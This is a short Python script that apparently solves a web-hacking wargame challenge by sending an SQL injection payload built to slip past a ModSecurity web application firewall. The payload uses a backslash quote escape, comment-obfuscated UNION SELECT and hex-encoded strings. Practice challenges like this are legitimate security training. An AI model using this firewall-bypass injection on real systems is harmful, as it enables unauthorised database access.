import requests

url = "https://modsec.rubiya.kr/chall/cyclops_9d6a565d1cb6c38a06a6b0815344e29e.php"

res = requests.get(url, params={
    'id': '\\',
    'pw': 'and 2<@ union/**/select 0x6669727374,0x7365636f6e64#'
}, cookies={'PHPSESSID': '162bkd3sg78lfq6ie2d4f7rdk1'})

if "forbidden" in res.text.lower():
    print("> Blocked")

if "clear" in res.text.lower():
    print("> Success")